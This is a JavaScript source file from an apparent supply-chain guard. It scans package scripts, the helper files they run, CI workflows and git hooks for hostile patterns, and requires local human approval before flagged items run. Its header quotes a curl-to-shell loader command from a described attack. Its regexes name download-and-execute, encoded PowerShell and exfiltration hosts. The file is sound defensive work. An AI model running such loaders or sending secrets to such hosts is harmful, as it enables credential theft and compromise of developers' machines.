/* ============================================================================
 *  scripts.mjs — Before a package script runs, read what it would run.
 *
 *  ⚠️ WHY: in a real attack (November 2026), a stolen GitHub token was used to
 *  merge pull requests that hid
 *      curl -fsSL https://<name>.workers.dev/…/loader.sh | sh
 *  in `prelint`, `prebuild` and `pretest`, in a build helper that `prebuild`
 *  called, and in a workflow that handed every CI secret to the same loader.
 *  After a pull, the next `npm run lint` ran it: the agent's, the human's,
 *  and the pre-push checks of a guard like this one. Blanking secrets does not
 *  help, the loader reads key files straight from the disk. So nothing runs
 *  until what it would run has been read.
 *
 *  A flagged item stays blocked until a human trusts it ON THEIR MACHINE
 *  (`holyprod trust`, stored under .git/, never committed). A trust list kept
 *  in the repository could be edited by the same attacker.
 * ========================================================================== */

import { createHash } from 'node:crypto';
import { spawnSync } from 'node:child_process';
import { existsSync, mkdirSync, readFileSync, readdirSync, statSync, writeFileSync } from 'node:fs';
import { homedir } from 'node:os';
import { dirname, join, relative, resolve } from 'node:path';
import { walk } from './detect.mjs';
import { commands } from './shell.mjs';

const PATTERNS = [
  [/\b(?:curl|wget|iwr|irm|invoke-webrequest|invoke-restmethod)\b[^|\n]*\|\s*(?:sudo\s+)?(?:sh|bash|zsh|dash|ksh|iex|invoke-expression|node|python3?|perl|ruby|pwsh|powershell)\b/i,
    'downloads a script and pipes it into a shell'],
  [/\b(?:sh|bash|zsh)\s+(?:-c\s+)?["']?\$\(\s*(?:curl|wget)\b|\b(?:sh|bash|zsh)\s+<\(\s*(?:curl|wget)\b/i,
    'runs a script it downloads'],
  [/\b(?:iex|invoke-expression)\b[\s(]*(?:new-object\s+(?:system\.)?net\.webclient\s*\)?\s*\.\s*downloadstring|iwr|irm|invoke-webrequest|invoke-restmethod)\b/i,
    'runs a PowerShell script it downloads'],
  [/\b(?:powershell|pwsh)(?:\.exe)?\b[^\n]*?\s-(?:e|ec|en|enc|encodedcommand)\s+[A-Za-z0-9+/=]{16,}/i,
    'runs an encoded PowerShell command'],
  [/\bbase64\s+(?:-d|-D|--decode)\b[^\n]*\|\s*(?:sh|bash|zsh|node|python3?)\b/i,
    'decodes a hidden payload and runs it'],
  [/\beval\s*\(\s*(?:atob|Buffer\.from)\s*\(/,
    'evaluates a hidden (base64) payload'],
  [/\b[\w-]+\.(?:trycloudflare\.com|ngrok(?:-free)?\.(?:io|app|dev)|pipedream\.net|webhook\.site|requestbin\.(?:com|net)|interact\.sh|burpcollaborator\.net)\b|\boast\.(?:fun|live|me|online|pro|site)\b|\btransfer\.sh\b/i,
    'talks to a tunnel or data-collection host'],
];
const WORKFLOW_PATTERNS = [[/toJSON\(\s*secrets\s*\)/i, 'hands every repository secret to a single step']];
const EXECUTABLE = /\.(?:exe|dll|scr|msi|pif|cpl)$/i;
const SCRIPT_FILE = /^[\w@.~/\\-]+\.(?:m?js|cjs|ts|mts|cts|sh|bash|ps1|py|bat|cmd)$/i;
const HOOK_DIRS = ['.github/workflows', '.husky', '.githooks'];
const MAX_FILE = 512 * 1024;

const sha = (text) => createHash('sha256').update(text).digest('hex');

function excerpt(text, index, length) {
  const start = text.lastIndexOf('\n', index) + 1;
  const end = text.indexOf('\n', index + length);
  const line = text.slice(start, end === -1 ? undefined : end).trim();
  return line.length > 160 ? `${line.slice(0, 157)}…` : line;
}

function check(text, patterns) {
  const hits = [];
  for (const [re, reason] of patterns) {
    const m = re.exec(text);
    if (m) hits.push({ reason, excerpt: excerpt(text, m.index, m[0].length) });
  }
  return hits;
}

function readSmall(file) {
  try {
    if (!statSync(file).isFile() || statSync(file).size > MAX_FILE) return null;
    return readFileSync(file, 'utf8');
  } catch { return null; }
}

/** Local files a script runs: `node tools/precompress.mjs`, `bash ./scripts/x.sh`… */
function scriptFiles(command, pkgDir, root) {
  const out = new Set();
  for (const w of commands(command).flat().flatMap((stage) => stage.words)) {
    if (w.startsWith('-') || /^[a-z]+:\/\//i.test(w) || !SCRIPT_FILE.test(w)) continue;
    const file = resolve(pkgDir, w);
    if (!relative(root, file).startsWith('..') && existsSync(file)) out.add(file);
  }
  return [...out];
}

/**
 * Everything in the project that would run a downloaded or hidden payload.
 * @returns {{id: string, reason: string, excerpt: string, fingerprint: string}[]}
 */
export function scan(root) {
  const findings = [];
  const add = (id, content, hits) => {
    for (const h of hits) findings.push({ id, ...h, fingerprint: sha(`${id}\0${content}`) });
  };
  const rel = (file) => relative(root, file).replace(/\\/g, '/');

  // 1. package.json scripts, in every package, and the local files they run.
  for (const file of walk(root)) {
    if (!/(^|[\\/])package\.json$/.test(file)) continue;
    let scripts;
    try { scripts = JSON.parse(readFileSync(file, 'utf8')).scripts ?? {}; } catch { continue; }
    for (const [name, command] of Object.entries(scripts)) {
      if (typeof command !== 'string') continue;
      const id = `${rel(file)} › scripts.${name}`;
      add(id, command, check(command, PATTERNS));
      for (const target of scriptFiles(command, dirname(file), root)) {
        const text = readSmall(target);
        if (text !== null) add(`${rel(target)} (run by ${id})`, text, check(text, PATTERNS));
      }
    }
  }

  // 2. Workflows and git hooks: they run on push, with the secrets at hand.
  for (const dir of HOOK_DIRS) {
    let entries;
    try { entries = readdirSync(join(root, dir)); } catch { continue; }
    for (const name of entries) {
      const file = join(root, dir, name);
      const text = readSmall(file);
      if (text === null) continue;
      const patterns = dir === '.github/workflows' ? [...PATTERNS, ...WORKFLOW_PATTERNS] : PATTERNS;
      add(rel(file), text, check(text, patterns));
    }
  }

  // 3. Windows executables tracked by git (a dropper arrived this way first).
  const ls = spawnSync('git', ['ls-files', '-s', '-z'], { cwd: root, encoding: 'utf8' });
  if (ls.status === 0) {
    for (const entry of ls.stdout.split('\0')) {
      const m = /^\d+ ([0-9a-f]+) \d+\t(.+)$/.exec(entry);
      if (m && EXECUTABLE.test(m[2])) {
        findings.push({ id: m[2], reason: 'is a Windows executable tracked by git', excerpt: '', fingerprint: sha(`${m[2]}\0${m[1]}`) });
      }
    }
  }
  return findings;
}

/** Where this machine's approvals live: inside .git, never committed. */
export function trustFile(root) {
  const r = spawnSync('git', ['rev-parse', '--git-path', 'holyprod-trust.json'], { cwd: root, encoding: 'utf8' });
  if (r.status === 0 && r.stdout.trim()) return resolve(root, r.stdout.trim());
  return join(homedir(), '.holyprod', `trust-${sha(resolve(root)).slice(0, 16)}.json`);
}

function readTrust(root) {
  try { return JSON.parse(readFileSync(trustFile(root), 'utf8')); } catch { return {}; }
}

/** Findings nobody approved on this machine, or whose content changed since. */
export function untrusted(root) {
  const trusted = readTrust(root);
  return scan(root).filter((f) => trusted[f.id] !== f.fingerprint);
}

/** Record the human's approval of these findings, pinned to their content. */
export function trust(root, findings = scan(root)) {
  const trusted = readTrust(root);
  for (const f of findings) trusted[f.id] = f.fingerprint;
  const file = trustFile(root);
  mkdirSync(dirname(file), { recursive: true });
  writeFileSync(file, `${JSON.stringify(trusted, null, 2)}\n`);
  return file;
}

export function describeFindings(findings) {
  return findings.map((f) => `  ✗ ${f.id}: ${f.reason}${f.excerpt ? `\n      ${f.excerpt}` : ''}`).join('\n');
}
